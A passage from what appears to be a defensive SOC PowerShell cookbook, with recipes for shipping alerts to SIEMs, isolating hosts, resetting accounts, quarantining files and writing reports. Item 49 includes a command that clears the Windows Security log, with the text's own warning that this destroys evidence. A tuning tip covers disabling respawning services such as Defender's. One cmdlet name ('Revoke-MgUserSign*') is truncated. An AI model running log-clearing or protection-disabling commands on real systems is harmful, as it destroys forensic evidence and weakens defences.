**Tuning:** for batch sends, concatenate JSON events with `\n` and POST to `/services/collector/event` — HEC handles NDJSON natively.

---

### 39. Ship event to Sentinel Data Collector

```powershell
$workspace = "your-guid"
$sharedKey = "your-key-base64"
$logType = "PsDetector"

$body = @(@{rule_id="LSASS_001"; host="WIN10-LAB-02"}) | ConvertTo-Json
$date = (Get-Date).ToUniversalTime().ToString("r")
$stringToSign = "POST`n$($body.Length)`napplication/json`nx-ms-date:$date`n/api/logs"

$hmac = [System.Security.Cryptography.HMACSHA256]::new([Convert]::FromBase64String($sharedKey))
$sig = [Convert]::ToBase64String($hmac.ComputeHash([Text.Encoding]::UTF8.GetBytes($stringToSign)))

Invoke-RestMethod -Uri "https://$workspace.ods.opinsights.azure.com/api/logs?api-version=2016-04-01" `
    -Method Post -Body $body -ContentType "application/json" `
    -Headers @{
        "Authorization" = "SharedKey ${workspace}:$sig"
        "Log-Type"      = $logType
        "x-ms-date"     = $date
    }
```

**Sample output:** silent on success (HTTP 200).

**Tuning:** events land in Log Analytics under `<logType>_CL`. Allow ~10 minutes for first-time schema discovery.

---

### 40. Bulk-write events to Elasticsearch

```powershell
$es = "http://elastic:9200"
$auth = @{ Authorization = "ApiKey <base64>" }

$bulk = New-Object System.Text.StringBuilder
1..100 | ForEach-Object {
    [void]$bulk.AppendLine('{"index":{"_index":"alerts-2026.05"}}')
    [void]$bulk.AppendLine((@{rule_id="R$_"; host="lab"} | ConvertTo-Json -Compress))
}

Invoke-RestMethod -Uri "$es/_bulk" -Method Post -Headers $auth -Body $bulk.ToString() -ContentType "application/x-ndjson"
```

**Sample output:** `{"took":15,"errors":false,...}`

**Tuning:** chunk at 500–1000 documents per bulk POST — bigger chunks blow OOM, smaller chunks lose throughput.

---

### 41. Isolate host (firewall lockdown)

**Lab only.** Cuts the host off from everything except a defined management subnet.

```powershell
$mgmtCidr = "10.99.0.0/16"
# Block all inbound, all outbound
New-NetFirewallRule -DisplayName "AE_LOCKDOWN_IN_BLOCK"  -Direction Inbound  -Action Block -Profile Any
New-NetFirewallRule -DisplayName "AE_LOCKDOWN_OUT_BLOCK" -Direction Outbound -Action Block -Profile Any
# Allow management
New-NetFirewallRule -DisplayName "AE_LOCKDOWN_MGMT_IN"  -Direction Inbound  -Action Allow -RemoteAddress $mgmtCidr
New-NetFirewallRule -DisplayName "AE_LOCKDOWN_MGMT_OUT" -Direction Outbound -Action Allow -RemoteAddress $mgmtCidr
```

**Sample output:** confirmation of each rule created.

**Tuning:** revert with `Get-NetFirewallRule -DisplayName "AE_LOCKDOWN_*" | Remove-NetFirewallRule`.

---

### 42. Force AD password reset for compromised user

```powershell
# Requires ActiveDirectory module
Set-ADAccountPassword -Identity jdoe -NewPassword (ConvertTo-SecureString -AsPlainText "Temp-Replace-Me-2026!" -Force) -Reset
Set-ADUser -Identity jdoe -ChangePasswordAtLogon $true
# Revoke all sessions
Get-ADUser jdoe -Properties LastLogon | Disable-ADAccount
Start-Sleep -Seconds 5
Enable-ADAccount jdoe   # disable+enable forces token reset on next logon
```

**Sample output:** silent on success.

**Tuning:** for cloud / Entra ID accounts use `Revoke-MgUserSign* -UserId jdoe@domain.com`.

---

### 43. Disable a Windows service

```powershell
$svc = "SuspiciousSvc"
Stop-Service $svc -Force
Set-Service $svc -StartupType Disabled
# Confirm
Get-Service $svc | Select Name, Status, StartType
```

**Sample output:**
```
Name           Status  StartType
----           ------  ---------
SuspiciousSvc  Stopped Disabled
```

**Tuning:** for services that respawn (Defender's resilience features), also `sc.exe config <name> start= disabled` and reboot.

---

### 44. Quarantine file via copy + delete

```powershell
$src = "C:\Users\public\downloads\update.exe"
$quar = "C:\Quarantine\$(Get-Date -Format 'yyyyMMdd-HHmmss')-$([System.IO.Path]::GetFileName($src))"

New-Item -ItemType Directory -Path "C:\Quarantine" -Force | Out-Null
Copy-Item $src $quar
Remove-Item $src -Force
"Quarantined: $src -> $quar"
```

**Sample output:**
```
Quarantined: C:\Users\public\downloads\update.exe -> C:\Quarantine\20260523-091109-update.exe
```

**Tuning:** zip-encrypt the quarantined copy with a known password to prevent re-execution if the quarantine folder is itself a target.

---

### 45. Daily summary HTML report

```powershell
$alerts = Import-Csv alerts.csv
$html = @"
<html><body><h1>SOC Summary $(Get-Date -Format 'yyyy-MM-dd')</h1>
<p>Total: $($alerts.Count) alerts</p>
<table border=1><tr><th>Time</th><th>Rule</th><th>Host</th><th>Severity</th></tr>
$($alerts | ForEach-Object { "<tr><td>$($_.time)</td><td>$($_.rule)</td><td>$($_.host)</td><td>$($_.severity)</td></tr>" } | Out-String)
</table></body></html>
"@
$html | Out-File summary.html
```

**Sample output:** `summary.html` ready to email or host.

**Tuning:** use `ConvertTo-Html` with `-PreContent` / `-PostContent` for fewer hand-rolled HTML strings.

---

### 46. Schedule a recurring detection script

```powershell
$action = New-ScheduledTaskAction -Execute "powershell.exe" `
    -Argument "-NoProfile -File C:\Scripts\hunt_lsass.ps1"
$trigger = New-ScheduledTaskTrigger -Daily -At 1am
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -RunLevel Highest
Register-ScheduledTask -TaskName "SOC_Hunt_LSASS" -Action $action -Trigger $trigger -Principal $principal
```

**Sample output:** task registered.

**Tuning:** for tasks that need to survive across patch cycles, use `-Triggers (..., ...)` with both startup + daily triggers.

---

### 47. Watch a directory for new files

```powershell
$watcher = [System.IO.FileSystemWatcher]::new("C:\Logs\inbound", "*.json")
$watcher.EnableRaisingEvents = $true
Register-ObjectEvent $watcher Created -Action {
    "New file: $($EventArgs.FullPath)" | Out-Host
    # parse logic here
}
```

**Sample output:**
```
New file: C:\Logs\inbound\2026-05-23.json
```

**Tuning:** `FileSystemWatcher` fires `Created` before writers finish; wait for size to stabilize before processing.

---

### 48. Pull recent Defender alerts via Graph API

```powershell
$token = $env:GRAPH_TOKEN
$alerts = Invoke-RestMethod `
    -Uri "https://graph.microsoft.com/v1.0/security/alerts_v2?`$top=50&`$orderby=createdDateTime desc" `
    -Headers @{Authorization = "Bearer $token"}

$alerts.value | Where-Object severity -in "high","medium" |
    Select-Object createdDateTime, title, severity,
        @{n="DeviceName";e={$_.evidence | Where-Object '@odata.type' -like '*deviceEvidence*' | Select-Object -Expand deviceDnsName -First 1}}
```

**Sample output:**
```
createdDateTime     title                       severity DeviceName
---------------     -----                       -------- ----------
2026-05-23T09:11Z   LSASS suspicious access     High     WIN10-LAB-02
```

**Tuning:** for token acquisition with managed identity: `Connect-MgGraph -Identity`. For client-cred flow, exchange your client ID+secret for a token.

---

### 49. Backup Security log to evtx and clear

```powershell
$dst = "C:\Backups\Security-$(Get-Date -Format 'yyyyMMdd-HHmmss').evtx"
wevtutil epl Security $dst
wevtutil cl Security
"Backed up Security log to $dst"
```

**Sample output:**
```
Backed up Security log to C:\Backups\Security-20260523-091109.evtx
```

**Tuning:** **never** do `wevtutil cl Security` in production unless you have a backup pipeline that's already captured the events. Clearing the Security log destroys evidence.

---

### 50. Generate markdown report from alert JSON

```powershell
$alert = Get-Content alert.json -Raw | ConvertFrom-Json
@"
# Alert $($alert.id)

**Rule:** $($alert.rule_name)
**Severity:** $($alert.severity)
**Detected:** $($alert.ts)

## Affected entities
$($alert.entities.PSObject.Properties | ForEach-Object { "- $($_.Name): ``$($_.Value)``" } | Out-String)

## Raw event
``````json
$($alert.raw | ConvertTo-Json -Depth 10)
``````
"@ | Out-File "report-$($alert.id).md"
```

**Sample output:** `report-9384.md` written.

**Tuning:** for batched reports, wrap in `Get-ChildItem *.json | ForEach-Object { ... }`. Add a Slack-message variant that posts the same markdown to a channel.

---

## License

MIT. See [LICENSE](LICENSE).
